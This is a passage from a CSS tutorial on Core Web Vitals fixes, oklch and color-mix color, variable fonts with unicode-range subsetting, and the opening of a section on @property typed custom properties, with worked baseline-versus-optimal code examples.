Example 1: Why `@import` Inside CSS Delays LCP vs Parallel `<link>` Tags

A. Sequential `@import` Waterfall (adds +1 full network RTT to First Paint & LCP!):
   [HTML] --> [Download main.css] --> (Parse discovers @import!) --> [Download tokens.css] --> [First Paint]

B. Parallel `<link rel="stylesheet">` in HTML `<head>` (Preload Scanner fires both at t = 0ms!):
   [HTML] --> [Download tokens.css] ──┐
          └-> [Download main.css  ] ──┴--> [First Paint 1 RTT earlier!]
```

> **Analogy** 📚
>
> **Picture it — lazy-typesetting an encyclopedia (`content-visibility: auto`)**
>
> Rendering a 60-chapter page without `content-visibility: auto` typesets and inks all 1,200 pages before letting the reader look at Page 1. **`content-visibility: auto`** prints Page 1 instantaneously, reserves estimated `360px` chapter spacers (`contain-intrinsic-size: auto 360px`) for Chapters 2–60 so the bookmark ribbon stays accurate, still lets the index (`Ctrl+F`) search every chapter, and typesets Chapter 14 just before your eyes scroll onto it.

> **Interactive animation:** `t35-containment-cwv`

```javascript
// Exact W3C Layout Instability (CLS) single-frame score calculator
function computeClsShift(viewportHeight, shiftedBoxHeight, oldTop, newTop) {
    const distance = Math.abs(newTop - oldTop);
    const impactHeight = Math.min(viewportHeight, shiftedBoxHeight + distance);
    const impactFraction = impactHeight / viewportHeight;
    const distanceFraction = distance / viewportHeight;
    return Number((impactFraction * distanceFraction).toFixed(4));
}

// Late 200px top banner pushes a 500px <main> from y=60 down to y=260 on an 800px screen:
// CLS = 0.2188 -> MORE THAN DOUBLE the 0.10 failure threshold in one single shift!
console.log(computeClsShift(800, 500, 60, 260)); // 0.2188
```

- **Strength — `content-visibility: auto` delivers React-virtual-list render speed with zero JS and intact `Ctrl+F` + SEO.** Off-screen subtrees remain in the DOM for search and assistive tech while skipping layout/paint work.
- **Weakness — `content-visibility: auto` implies `contain: layout style paint`, clipping overflowing tooltips!** Do not place `content-visibility: auto` directly on a wrapper whose non-Top-Layer child dropdown must protrude outside the section's border box.

> **Warning**
>
> Never apply `content-visibility: auto` to **above-the-fold** sections (Sections 1–2 visible on initial load)! Above-the-fold sections must render immediately anyway, and putting placeholder intrinsic estimates on visible regions risks causing an initial layout shift on first measurement. Apply it strictly to below-the-fold chapters/cards!

### Questions

1. Cut Initial Render Time on a 50-Chapter Documentation Page by 80% While Preserving `Ctrl+F` (`content-visibility: auto`)

```text
Scenario: A single-page API reference renders 50 `<section class="api-chapter">` blocks (18,000 DOM nodes), taking `390ms` of initial Layout + Paint blocking INP on load. Virtualizing in JS broke `Cmd+F` Find-in-Page and `#hash` anchor jumps!
Fix initial render cost in 3 lines of CSS while keeping `Cmd+F` and `#hash` links 100% functional.
```

#### 1. Baseline: Uncontained 18,000-Node Eager Layout **390ms Initial Layout Block**

Browser lays out and records paint display lists for all 50 chapters before frame 1 even though only 2 chapters fit in the viewport.

```html
<section class="api-chapter-eager" id="webhooks">
    <h2>Chapter 42 — Webhooks</h2>
    <p>Payload signing specification...</p>
</section>
```

```css
.api-chapter-eager {
    padding-block: 2rem;
}
```

#### 2. Optimal: Below-the-Fold `content-visibility: auto` + `contain-intrinsic-size: auto 480px` **~45ms Initial Render + Intact `Ctrl+F`**

Skip rendering on below-the-fold chapters (`:nth-child(n + 3)`), provide `auto 480px` intrinsic height memory so scrolling back up never shifts the scrollbar, and keep all text in the DOM for `Ctrl+F` and `#webhooks` deep links!

```html
<section class="api-chapter" id="intro"><h2>Chapter 1 — Authentication</h2></section>
<section class="api-chapter" id="rate-limits"><h2>Chapter 2 — Rate Limits</h2></section>
<!-- Chapters 3..50 skip initial layout & paint until scrolled near or targeted by Ctrl+F / #hash! -->
<section class="api-chapter" id="webhooks"><h2>Chapter 42 — Webhooks</h2></section>
```

```css
/* Chapters 1-2 render eagerly above the fold; Chapters 3+ defer layout/paint safely */
.api-chapter:nth-child(n + 3) {
    content-visibility: auto;
    contain-intrinsic-size: auto 480px;
}
/* Result: Initial layout drops ~80%; Cmd+F for "Webhooks" and #webhooks links still jump accurately! */
```

> **Interactive animation:** `q35-cwv-containment`

2. Fix Three Core Web Vitals Regressions: `@import` CSS Waterfall, Late `background-image` Hero LCP, and Async Ad Slot CLS

```text
Scenario: Audit a news article failing Core Web Vitals (`LCP = 3.8s`, `CLS = 0.24`):
  1. `app.css` starts with `@import url("/fonts-and-tokens.css");`.
  2. The hero photo is loaded via `.hero { background-image: url("/hero.avif"); height: 420px; }` (hidden from the HTML Preload Scanner!).
  3. An async promo slot `<div id="promo-banner"></div>` above `<main>` injects a `120px` banner `900ms` after load, shifting `<main>` down!
Fix all three in HTML + CSS.
```

#### 1. Baseline: `@import` + CSS `background-image` Hero + Unsized Async Banner **3.8s LCP + 0.24 CLS**

Preload Scanner cannot see inside CSS files until `app.css` downloads, delaying both `tokens.css` and `hero.avif`, while `#promo-banner` grows from `0px → 120px` after First Paint.

```html
<head>
    <link rel="stylesheet" href="/app.css" />
</head>
<body>
    <div id="promo-banner"></div>
    <div class="hero-bg-bug"><h1>Breaking Release</h1></div>
</body>
```

```css
@import url("/fonts-and-tokens.css"); /* Sequential waterfall RTT! */
.hero-bg-bug {
    height: 420px;
    background-image: url("/hero.avif"); /* Discovered late after CSSOM build! */
}
```

#### 2. Optimal: Parallel `<link>` Tags + Preload-Discoverable `<img fetchpriority="high">` Grid Overlay + Reserved `min-block-size` Slot **<= 1.6s LCP + 0.00 CLS**

Move stylesheets to parallel `<link>` tags in `<head>`, reserve `min-block-size: 120px` on `#promo-banner` from millisecond 0, and render the hero via `<img fetchpriority="high">` layered under the headline in a single-cell CSS Grid!

```html
<head>
    <link rel="stylesheet" href="/fonts-and-tokens.css" />
    <link rel="stylesheet" href="/app.css" />
</head>
<body>
    <aside id="promo-banner" class="promo-slot" aria-label="Announcement"></aside>

    <section class="hero-grid">
        <img
            class="hero-media"
            src="/hero.avif"
            width="1600"
            height="680"
            fetchpriority="high"
            alt="Global edge network map" />
        <div class="hero-copy">
            <h1>Breaking Release</h1>
        </div>
    </section>
</body>
<!-- Preload scanner starts /fonts-and-tokens.css, /app.css, AND /hero.avif in parallel at t=0ms; CLS = 0.00! -->
```

```css
.promo-slot {
    min-block-size: 120px; /* Reserves exact slot height before async injection -> 0.00 CLS! */
    contain: layout;
}

.hero-grid {
    display: grid;
}

.hero-media,
.hero-copy {
    grid-area: 1 / 1; /* Stacks headline cleanly over real <img> without position:absolute collapse */
}

.hero-media {
    inline-size: 100%;
    block-size: 420px;
    object-fit: cover;
}
```

3. Metric-Matched Fallback `@font-face` (`size-adjust` + `ascent-override`) Eliminating Web-Font Swap CLS

```text
Scenario: `font-display: swap` prevents invisible text (FOIT), but when your custom geometric sans-serif swaps in over wider/shorter `Arial` at `400ms`, a 10-line article reflows onto 11 lines, shifting headings downward (`CLS = 0.09`). Match fallback metrics in pure CSS `@font-face` descriptors!
```

#### 1. Baseline: Raw `Arial` Fallback With Unmatched x-Height & Advance Width **Paragraph Line-Count Jump on Swap**

Raw `Arial` wraps at different word boundaries than `"Plus Jakarta Sans"`, shifting block heights when the WOFF2 finishes loading.

```css
body {
    font-family: "Plus Jakarta Sans", Arial, sans-serif;
}
```

#### 2. Optimal: Metric-Calibrated Local Fallback `@font-face` Using `size-adjust` & `ascent-override` **Zero Line-Wrap Reflow on Swap**

Define a synthetic `@font-face` wrapping `local("Arial")` with calibrated `size-adjust`, `ascent-override`, and `descent-override` so line breaks and box heights match the web font within `< 1px`!

```css
@font-face {
    font-family: "Jakarta Fallback";
    src: local("Arial");
    size-adjust: 103.5%;
    ascent-override: 96%;
    descent-override: 24%;
    line-gap-override: 0%;
}

@font-face {
    font-family: "Plus Jakarta Sans";
    src: url("/fonts/jakarta-var.woff2") format("woff2");
    font-weight: 400 700;
    font-display: swap;
}

body {
    font-family: "Plus Jakarta Sans", "Jakarta Fallback", sans-serif;
}
/* Fallback renders instantaneously at t=0ms with calibrated line breaks -> ~0.000 CLS when WOFF2 swaps in! */
```

---

<a id="unit-7"></a>

## Unit 7 — Color Science, Design Systems & Large-Scale CSS Architecture

How perceptual color spaces (`oklch`), variable fonts, Houdini typed `@property` tokens, Shadow DOM / CSS Modules / utility architectures, high-contrast accessibility modes, and CSS security defences keep large multi-team design systems resilient.

---

<a id="36-perceptual-color-spaces-and-color-mix"></a>

## 36. Perceptual Color Spaces (`oklch`), Wide Gamut (`display-p3`), `color-mix()` & `light-dark()`

### Theory

- **Perceptually Uniform Space** `oklch(L C H / alpha)` <!-- great -->
- **HSL `50%` Yellow vs Blue** `12.9x Luminance Lie!` <!-- bad -->
- **Dynamic Tint/Shade Mixing** `color-mix(in oklch, ...)` <!-- great -->
- **1-Line Dual-Theme Value** `light-dark(#0f172a, #f8fafc)` <!-- great -->

For twenty-five years, CSS forced designers into cylindrical sRGB **`hsl()`** — a mathematical coordinate hack from 1970s television hardware whose "Lightness" (`L`) completely ignores human retinal cone sensitivity (`hsl(60 100% 50%)` yellow has **`0.928` luminance** while `hsl(240 100% 50%)` blue has **`0.072` luminance** — making automated accessible hover/badge palettes in HSL impossible!). CSS Color Level 4 & 5 solve this permanently.

1. **`oklch(L C H / alpha)` — Why It Replaces `hsl()` for Design Systems:**
   - **`L` (Perceptual Lightness `0..1` or `0%..100%`):** Derived from Björn Ottosson's 2020 **Oklab** human-vision model. Rotate hue `H` across all `360°` while keeping `L = 0.72` fixed, and **every single status badge (green, amber, blue, violet, rose) maintains near-identical WCAG contrast against `#0f172a`**!
   - **`C` (Chroma `0` to `~0.37`):** Color vividness (`0` = neutral grey; `0.12–0.18` = rich sRGB UI colors; `0.22–0.32` = vivid **Display-P3 wide-gamut** colors automatically gamut-mapped on older sRGB monitors without needing `@media (color-gamut: p3)`!).
   - **`H` (Hue Angle `0..360`):** `~25` red/orange, `~90` yellow, `~145` green, `~185` teal, `~250` blue, `~305` violet.
   - **Bonus — Mud-Free Gradients:** Interpolating `linear-gradient(in oklch, #2dd4bf, #c084fc)` travels through vibrant perceptual intermediates instead of dipping through muddy desaturated sRGB grey in the middle!
2. **`color-mix(in oklch, <color1> <pct>, <color2>)` & Relative Color Syntax (`oklch(from var(--brand) ...)`):**
   - Generate hover tints, subtle `12%` translucent surface badges, and active borders from **one single `--brand` token** in pure CSS:
     - Subtle badge fill: `color-mix(in oklch, var(--brand) 14%, transparent)`
     - Hover brighten (+8% perceptual lightness): **`oklch(from var(--brand) calc(l + 0.08) c h)`**!
     - Alpha variant from any hex/named variable: **`oklch(from var(--brand) l c h / 0.2)`** (replaces the awkward `--brand-rgb: 45, 212, 191` triplet hack forever!).
3. **`color-scheme: light dark` & `light-dark(lightVal, darkVal)`:**
   - Setting `color-scheme: light dark` on `:root` adapts native browser scrollbars, form controls, and system canvas colors automatically, and unlocks **`color: light-dark(#0f172a, #f8fafc)`** — resolving to the first color in light mode and the second color in dark mode (even inside a nested `[data-theme="light"] { color-scheme: light; }` subtree without writing `@media (prefers-color-scheme: dark)`!).

```text
Example 1: HSL `L = 50%` Contrast Failure vs OKLCH `L = 75%` Uniform Accessibility

White text / dark #0f172a card with 3 status pills generated by rotating Hue ONLY:

A. HSL (`hsl(H 90% 50%)`):
   - Yellow (H=60):  luminance = 0.928 --> blinding neon on dark, unreadable white-on-yellow!
   - Blue   (H=240): luminance = 0.072 --> dark navy, unreadable dark-on-dark (1.8:1 FAIL)!

B. OKLCH (`oklch(0.76 0.14 H)`):
   - Yellow/Amber (H=85), Emerald (H=155), Blue (H=250), Violet (H=305)
   --> ALL FOUR share ~identical perceptual lightness & pass WCAG AA >= 6.5:1 on #0f172a!
```

> **Analogy** 🎛️
>
> **Picture it — uncalibrated volume knobs vs decibel meter**
>
> `hsl()` is a stereo mixer where setting Track 1 (Yellow) and Track 2 (Blue) both to `"5"` makes Track 1 blast at 95 dB and Track 2 whisper at 30 dB. **`oklch()`** calibrates the fader directly in **human-perceived decibels (`L`)**, so sliding across any instrument (`H`) keeps loudness rock-steady.

> **Interactive animation:** `t36-oklch-color-mix`

```javascript
// Proves why HSL `50%` Lightness breaks automated design-system contrast (12.9x luminance swing!)
function srgbToLinear(c8) {
    const c = c8 / 255;
    return c <= 0.04045 ? c / 12.92 : Math.pow((c + 0.055) / 1.055, 2.4);
}
function relLuminance(r, g, b) {
    return Number((0.2126 * srgbToLinear(r) + 0.7152 * srgbToLinear(g) + 0.0722 * srgbToLinear(b)).toFixed(3));
}

// Both are `L = 50%` at `100%` saturation in HSL: Yellow hsl(60 100% 50%) vs Blue hsl(240 100% 50%)
const lumYellow = relLuminance(255, 255, 0);
const lumBlue = relLuminance(0, 0, 255);
console.log(lumYellow, lumBlue, Number((lumYellow / lumBlue).toFixed(1)));
// 0.928 0.072 12.9
```

- **Strength — Delete `--brand-r, --brand-g, --brand-b` triplet boilerplate forever.** Both `color-mix(in oklch, var(--brand) 15%, transparent)` and relative color `oklch(from var(--brand) l c h / 15%)` accept **any** `--brand` hex/named/oklch color directly!
- **Weakness — `in oklch` hue interpolation takes the shorter arc by default (`shorter hue`).** Two opposite colors (`180°` apart) work cleanly via `shorter hue`, or you can request a full rainbow sweep explicitly with `linear-gradient(in oklch longer hue, ...)`.

> **Tip**
>
> Pair `:root { color-scheme: light dark; }` with `[data-theme="light"] { color-scheme: light; }` and `[data-theme="dark"] { color-scheme: dark; }`: now one token set using **`light-dark(#f8fafc, #0b0d10)`** honors **both** automatic OS preference **and** manual user theme-picker overrides with zero duplicated `@media` + `[data-theme]` token blocks!

### Questions

1. Generate an Accessible Multi-Hue Status Pill System From One `--hue` Token (`oklch` + `color-mix`)

```text
Scenario: Build `.status-pill` variants (`success`, `warning`, `info`, `purple`) where changing ONLY `--hue` (`155`, `80`, `240`, `305`) automatically computes:
  1. High-contrast foreground text (`L = 0.80` in dark mode, `L = 0.34` in light mode via `light-dark()`).
  2. A soft `14%` translucent surface tint and `32%` border via `color-mix(in oklch, ...)`.
  All four hues must maintain uniform perceived brightness and pass WCAG AA!
```

#### 1. Baseline: HSL `--hue` Formula (`hsl(var(--hue) 85% 50%)`) **Blue Fails Contrast on Dark; Yellow Fails on Light!**

Rotating `--hue` in `hsl()` makes `240` blue unreadable on dark cards and `60` yellow unreadable on white cards.

```html
<span class="pill-hsl" style="--hue: 240">Deploying</span>
<span class="pill-hsl" style="--hue: 60">Degraded</span>
```

```css
.pill-hsl {
    color: hsl(var(--hue) 85% 50%); /* 240 blue fails WCAG AA on dark; 60 yellow fails on light! */
}
```

#### 2. Optimal: Perceptual `oklch()` + `light-dark()` + `color-mix()` **Uniform WCAG AA Across Every Hue**

Lock perceptual lightness `L` (`0.36` on light surfaces, `0.80` on dark surfaces) and derive background and border directly via `color-mix()`!

```html
<span class="status-pill" data-tone="success">Healthy</span>
<span class="status-pill" data-tone="warning">Degraded</span>
<span class="status-pill" data-tone="info">Syncing</span>
<span class="status-pill" data-tone="purple">Canary</span>
<!-- All 4 hues render with uniform perceived brightness and >= 5.5:1 text contrast in both Light & Dark modes! -->
```

```css
:root {
    color-scheme: light dark;
}

.status-pill {
    --hue: 240;
    --_fg: light-dark(oklch(0.36 0.13 var(--hue)), oklch(0.80 0.13 var(--hue)));
    display: inline-flex;
    align-items: center;
    padding: 2px 10px;
    border-radius: 999px;
    color: var(--_fg);
    background: color-mix(in oklch, var(--_fg) 14%, transparent);
    border: 1px solid color-mix(in oklch, var(--_fg) 32%, transparent);
    font-size: 0.75rem;
    font-weight: 600;
}

.status-pill[data-tone="success"] { --hue: 155; }
.status-pill[data-tone="warning"] { --hue: 80; }
.status-pill[data-tone="info"]    { --hue: 240; }
.status-pill[data-tone="purple"]  { --hue: 305; }
```

> **Interactive animation:** `q36-oklch-palette`

2. Eliminate the Muddy Grey Midpoint in a Cyan-to-Coral Hero Gradient (`in oklch`)

```text
Scenario: `linear-gradient(90deg, #06b6d4, #f43f5e)` mixes complementary cyan and rose straight across the center of the sRGB cube, producing a dull, washed-out brownish-grey dead zone in the middle `40%–60%` of the banner! Fix the interpolation space in 2 words of CSS.
```

#### 1. Baseline: Default sRGB Rectangular Interpolation **Washed-Out Grey Center**

Straight-line interpolation between opposite sRGB corners passes right through the achromatic grey axis `(128, 128, 128)`!

```html
<div class="banner-muddy"></div>
```

```css
.banner-muddy {
    height: 12px;
    background: linear-gradient(90deg, #06b6d4, #f43f5e); /* Grey dead zone at 50%! */
}
```

#### 2. Optimal: Polar Perceptual Interpolation `linear-gradient(in oklch, ...)` **Vibrant Rich Midtones**

Interpolating polar coordinates (`L, C, H`) in `oklch` preserves full chroma `C` around the hue wheel instead of cutting through the grey center!

```html
<div class="banner-vibrant"></div>
<!-- Fallback sRGB gradient for legacy engines overridden cleanly by `in oklch` on modern browsers -->
```

```css
.banner-vibrant {
    block-size: 12px;
    border-radius: 999px;
    background: linear-gradient(90deg, #06b6d4, #f43f5e);
    background: linear-gradient(in oklch 90deg, #06b6d4, #f43f5e);
}
```

3. Replace Legacy `--accent-rgb: 45, 212, 191` Triplet Hacks With Relative Color Syntax & `color-mix()`

```text
Scenario: A legacy design system forces consumers to define BOTH `--brand: #2dd4bf;` AND `--brand-rgb: 45, 212, 191;` just to render `rgba(var(--brand-rgb), 0.2)` focus rings and hover states. Refactor so consumers pass ANY single `--brand` CSS color (`#hex`, `oklch(...)`, `rebeccapurple`) and get hover, active, and `20%` ring colors automatically!
```

#### 1. Baseline: Split `--brand` + `--brand-rgb` Variables **Breaks When Consumer Passes One Hex Token**

Updating `--brand: #a855f7` while forgetting `--brand-rgb` leaves teal focus rings around a purple button!

```css
:root {
    --brand: #a855f7;
    --brand-rgb: 45, 212, 191; /* Out-of-sync bug: teal ring on purple button! */
}
.btn-legacy:focus-visible {
    box-shadow: 0 0 0 3px rgba(var(--brand-rgb), 0.25);
}
```

#### 2. Optimal: Single `--brand` Token + `oklch(from var(--brand) ...)` Relative Color Syntax **1 Single Source of Truth**

Derive hover (`l + 0.06`), active (`l - 0.05`), and `25%` alpha ring directly from `--brand`!

```html
<button class="btn-modern" type="button" style="--brand: #a855f7">Save Policy</button>
<!-- Passing ANY single valid CSS color to --brand updates fill, hover, press, and 25% focus glow automatically! -->
```

```css
.btn-modern {
    --brand: #2dd4bf;
    background: var(--brand);
    color: #042f2e;
    transition: background-color 140ms ease, box-shadow 140ms ease;
}

.btn-modern:hover {
    background: oklch(from var(--brand) calc(l + 0.06) c h);
}

.btn-modern:active {
    background: oklch(from var(--brand) calc(l - 0.05) c h);
}

.btn-modern:focus-visible {
    outline: 2px solid var(--brand);
    outline-offset: 2px;
    box-shadow: 0 0 0 4px oklch(from var(--brand) l c h / 0.25);
}
```

---

<a id="37-variable-fonts-and-fluid-typography"></a>

## 37. Variable Fonts, Fluid Type Scales, OpenType Features & Subsetting

### Theory

- **1 Variable `.woff2` File** `Replaces 6–12 Static Weights!` <!-- great -->
- **Weight Range Descriptor** `font-weight: 100 900` <!-- great -->
- **Monospace Digit Alignment** `font-variant-numeric: tabular-nums` <!-- great -->
- **Missing Bold Weight (`700`)** `Browser Faux-Bold Smear!` <!-- bad -->

Static web typography required downloading four to eight separate files (`Regular.woff2`, `Medium.woff2`, `Bold.woff2`, `Italic.woff2`), adding HTTP overhead and preventing smooth weight interpolation. **OpenType Variable Fonts** pack continuous design axes into **one single WOFF2 file**, while **Fluid Modular Type Scales** harmonize hierarchy across mobile and desktop screens without jarring breakpoint jumps.

1. **Variable Font Axes (Registered Lowercase vs Custom Uppercase):**
   - Five registered 4-character axes map directly to high-level CSS properties (always prefer high-level properties over low-level `font-variation-settings`, because `font-variation-settings` overwrites **all** unspecified axes at once!):
     1. **`wght` (Weight):** `font-weight: 100 900` in `@font-face` unlocks any fractional weight like `font-weight: 540`!
     2. **`wdth` (Width):** `font-stretch: 75% 125%` condenses table headers cleanly on narrow columns.
     3. **`slnt` (Slant) & `ital` (Italic):** `font-style: oblique 0deg 12deg` / `italic`.
     4. **`opsz` (Optical Size):** `font-optical-sizing: auto` thickens delicate hairlines automatically at `12px` caption sizes and refines stroke contrast at `64px` display sizes!
   - Custom designer axes use **UPPERCASE** tags (`"GRAD"` Grade — thickens strokes on hover/dark-mode **without changing character horizontal advance width**, causing zero layout reflow!).
2. **Dark-Mode Halation & Faux-Bold Prevention:**
   - White text on a dark `#0b0d10` background exhibits optical **halation** (glowing slightly thicker to the human eye than black text on white paper). Dropping dark-mode variable font `"GRAD"` slightly (or `font-weight: 380` vs `400`) restores crisp optical parity!
   - **Faux Bold / Faux Italic Trap:** If `@font-face` only declares `font-weight: 400` and your CSS renders `<strong>` (`700`), the browser algorithmically **smears and double-stamps glyphs** (*faux bold*)! Always declare the full variable range **`font-weight: 100 900`** in `@font-face` (or control synthesis with `font-synthesis: none`).
3. **OpenType Features & `unicode-range` Subsetting:**
   - **`font-variant-numeric`:** `tabular-nums` (fixed-width digits for live tables/timers), `slashed-zero` (distinguishes `0` from `O` in hashes/IDs), `diagonal-fractions`.
   - **`unicode-range` Subsetting:** Split Latin (`U+0000-00FF`), Latin-Extended, and Cyrillic/CJK into separate `@font-face` blocks sharing one `font-family` name — browsers download **only** the character shard actually used on the current page, shrinking initial font payload from `180 KB` down to `22 KB`!

```text
Example 1: Utopia Fluid Modular Type Scale (Tighter Ratio on Mobile, Wider Contrast on Desktop)

Mobile @ 360px (base = 1.00rem, Minor-Third ratio = 1.20x -> compact so h1 doesn't wrap onto 6 lines!):
  Step 0 (body): 1.000rem | Step 1 (h3): 1.200rem | Step 2 (h2): 1.440rem | Step 3 (h1): 1.728rem

Desktop @ 1280px (base = 1.125rem, Perfect-Fourth ratio = 1.333x -> dramatic editorial hierarchy!):
  Step 0 (body): 1.125rem | Step 1 (h3): 1.500rem | Step 2 (h2): 1.999rem | Step 3 (h1): 2.665rem
(Each step connects smoothly via one `--step-N: clamp(minRem, slopeVw + interceptRem, maxRem)` token!)
```

> **Analogy** 🎻
>
> **Picture it — piano keys vs violin fingerboard**
>
> Static font files are fixed piano keys (`400`, `700`): there is nothing in between, and each extra octave adds heavy iron strings to ship across the network. A **variable font** is a continuous violin string — one lightweight string glides smoothly across `380`, `525`, or `680` with optical resonance (`opsz`) tuned automatically to pitch.

> **Interactive animation:** `t37-variable-fonts-scale`

```javascript
// Modular type scale generator computing mobile (1.20x) vs desktop (1.333x) fluid bounds
function modularScaleStepRem(baseRem, ratio, step) {
    return Number((baseRem * Math.pow(ratio, step)).toFixed(3));
}

console.log([0, 1, 2, 3].map((s) => modularScaleStepRem(1.0, 1.2, s)));
// [ 1, 1.2, 1.44, 1.728 ]
console.log([0, 1, 2, 3].map((s) => modularScaleStepRem(1.125, 1.333, s)));
// [ 1.125, 1.5, 1.999, 2.665 ]
```

- **Strength — `"GRAD"` axis boldens active nav tabs with `0.00px` horizontal text shift.** Unlike `font-weight: 400 -> 700` (which widens glyphs and nudges neighboring horizontal nav links!), variable Grade thickens strokes inside fixed glyph advance boxes!
- **Weakness — `font-variation-settings` resets every unlisted custom axis.** Compose custom axes via CSS Custom Properties (`font-variation-settings: "GRAD" var(--grad, 0), "CASL" var(--casl, 0);`) so child rules only update `--grad: 120`!

> **Warning**
>
> A classic variable-font bug is writing `font-weight: 400;` (instead of **`font-weight: 100 900;`**) inside `@font-face`! When `@font-face` lists a single `400` weight, browsers clamp your variable font at `400` and **synthesize ugly faux-bold smears** for every `600` and `700` heading despite downloading the full variable WOFF2!

### Questions

1. Fix Faux-Bold Smearing on a Variable Font & Eliminate Horizontal Nav Jitter on Active Bold Tabs

```text
Scenario: A site loads `Inter-Variable.woff2`, yet `<h2>` headings look blurry/smeared (faux bold!), AND toggling `font-weight: 700` on active horizontal `.nav-tab` items pushes neighboring tabs sideways by `6px`!
Fix `@font-face` range declarations and eliminate horizontal tab-width shift.
```

#### 1. Baseline: Single-Weight `@font-face` + Width-Shifting `font-weight` Toggle **Faux-Bold Smear + 6px Tab Shift**

Missing `100 900` weight range disables variable `wght` axis, and `font-weight` changes horizontal glyph advance widths.

```html
<nav class="top-tabs">
    <a class="tab-jitter is-active" href="/overview">Overview</a>
    <a class="tab-jitter" href="/clusters">Clusters</a>
</nav>
```

```css
@font-face {
    font-family: "InterVar";
    src: url("/fonts/inter-var.woff2") format("woff2");
    font-weight: 400; /* BUG: clamps variable font to 400 and faux-bolds 700! */
}
.tab-jitter.is-active {
    font-weight: 700; /* Widens "Overview" by 6px, shifting "Clusters" sideways! */
}
```

#### 2. Optimal: `font-weight: 100 900` Range + Variable `"GRAD"` Axis (or Bold-Phantom `::after` Width Reservation) **True Variable Vectors + 0px Jitter**

Declare `font-weight: 100 900` + `font-synthesis: none`, and reserve the exact bold width via an invisible `height: 0; visibility: hidden; font-weight: 600` `::after` `attr(data-label)` (or use a `"GRAD"`-capable variable font like Roboto Flex)!

```html
<nav class="top-tabs" aria-label="Dashboard sections">
    <a class="nav-tab is-active" href="/overview" data-label="Overview">Overview</a>
    <a class="nav-tab" href="/clusters" data-label="Clusters">Clusters</a>
</nav>
<!-- Switching active tab changes weight cleanly from 450 -> 650 with 0.00px horizontal shift on neighbors! -->
```

```css
@font-face {
    font-family: "InterVar";
    src: url("/fonts/inter-var.woff2") format("woff2-variations");
    font-weight: 100 900; /* Unlocks full continuous variable weight axis! */
    font-display: swap;
}

.nav-tab {
    display: inline-grid;
    text-align: center;
    font-family: "InterVar", system-ui, sans-serif;
    font-weight: 450;
    font-synthesis: none;
}

/* Reserves exact 650-weight horizontal box at 0px height so active state causes 0px shift! */
.nav-tab::after {
    content: attr(data-label) / "";
    font-weight: 650;
    block-size: 0;
    overflow: hidden;
    visibility: hidden;
    pointer-events: none;
}

.nav-tab.is-active {
    font-weight: 650;
}
```

> **Interactive animation:** `q37-var-font-axes`

2. OpenType Numeric Alignment for Live Financial Order-Book & Hash Columns (`tabular-nums` + `slashed-zero`)

```text
Scenario: A real-time trading order book updates prices 10 times per second alongside commit hashes (`0x0O80...`). Proportional digits make every price tick vibrate horizontally, and `0` looks identical to `O`. Fix both via OpenType CSS properties.
```

#### 1. Baseline: Default Proportional Numerals **Digits Jitter Sideways on Every Tick**

In proportional sans-serif fonts, `"1"` is ~40% narrower than `"8"`, shifting decimals sideways on every update.

```html
<div class="order-row-prop">
    <code>0x0O8F1A</code>
    <span>$1,111.11</span>
</div>
```

```css
.order-row-prop {
    display: flex;
    justify-content: space-between;
}
```

#### 2. Optimal: `font-variant-numeric: tabular-nums slashed-zero` **Rock-Steady Columns + Unambiguous Zero**

OpenType `tnum` + `zero` features lock every digit `0–9` to an identical advance box and slash `0` cleanly.

```html
<div class="order-row">
    <code class="commit-id">0x0O8F1A</code>
    <span class="price-cell">$1,111.11</span>
</div>
<!-- "$1,111.11" and "$8,888.88" occupy the exact same pixel width; 0 and O are unmistakable -->
```

```css
.price-cell {
    font-variant-numeric: tabular-nums;
}

.commit-id {
    font-variant-numeric: tabular-nums slashed-zero;
}
```

3. Cut Initial Font Download by 85% With `unicode-range` Shard Splitting

```text
Scenario: A global site ships one `195 KB` multi-script WOFF2 covering Latin, Greek, and Cyrillic even though 92% of pages render pure English ASCII. Split into `unicode-range` shards so English readers download only `24 KB` while mixed-language pages fetch extra shards on demand automatically.
```

#### 1. Baseline: Monolithic `195 KB` All-Script WOFF2 **171 KB Wasted Critical-Path Bytes**

Every visitor pays the bandwidth cost of scripts that never appear on the current page.

```css
@font-face {
    font-family: "AcmeSans";
    src: url("/fonts/acme-all-195kb.woff2") format("woff2");
}
```

#### 2. Optimal: Same `font-family` Split Across Disjoint `unicode-range` Descriptors **24 KB Lazy-Sharded Fetch**

Browsers inspect DOM text characters against `unicode-range` and download a shard **only** if at least one matching codepoint renders on screen!

```css
/* Shard 1 (24 KB): Basic Latin — downloaded on English pages */
@font-face {
    font-family: "AcmeSans";
    src: url("/fonts/acme-latin.woff2") format("woff2");
    font-weight: 100 900;
    font-display: swap;
    unicode-range: U+0000-00FF, U+2000-206F, U+20AC;
}

/* Shard 2 (19 KB): Cyrillic — 0 network requests unless a Cyrillic character actually renders! */
@font-face {
    font-family: "AcmeSans";
    src: url("/fonts/acme-cyrillic.woff2") format("woff2");
    font-weight: 100 900;
    font-display: swap;
    unicode-range: U+0400-045F, U+0490-0491, U+04B0-04B1;
}
```

---

<a id="38-typed-custom-properties-and-design-tokens"></a>

## 38. `@property` Typed Custom Properties & Multi-Tier Design Token Systems

### Theory

- **Houdini Type Registration** `@property --angle { syntax: "<angle>"; ... }` <!-- great -->
- **Animates Gradients Smoothly?** `Yes (via Typed --var)!` <!-- great -->
- **`inherits: false` Speedup** `Skips Subtree Re-Cascade!` <!-- great -->
- **3-Tier Token Architecture** `Primitive -> Semantic -> Component` <!-- great -->

Raw `--custom-properties` are **untyped string token streams**: the browser does not know that `--spin: 0deg` is an angle or `--glow: #2dd4bf` is a color, so it **cannot interpolate `--spin` smoothly inside `conic-gradient(from var(--spin), ...)`**, and every mutation on `:root` cascades down through every node in the subtree. **`@property`** (CSS Properties and Values API) upgrades custom properties into **first-class typed, validated, animatable CSS properties**!

1. **The Three Mandatory `@property` Descriptors:**
   - **`syntax`:** Type contract (`"<color>"`, `"<length>"`, `"<percentage>"`, `"<length-percentage>"`, `"<angle>"`, `"<number>"`, `"<integer>"`, or `"*"` universal). If someone assigns an invalid value (`--spin: banana`), the parser rejects it safely back to `initial-value` (or inherited value) instead of breaking `var(--spin)` consumers at computed-value time!
   - **`inherits: true | false`:** Setting **`inherits: false`** on local animation or component variables (like `--angle` on a spinning card border or `--mouse-x` on a spotlight) tells the engine **not to propagate updates down to 500 descendant nodes** — slashing style-recalculation cost!
   - **`initial-value`:** Mandatory guaranteed-valid default (e.g. `0deg`, `#2dd4bf`, `0px`; note: `initial-value` must be computationally independent — write `0px`, not `1rem` or `var(--other)`!).
2. **Three-Tier Production Design Token Architecture:**
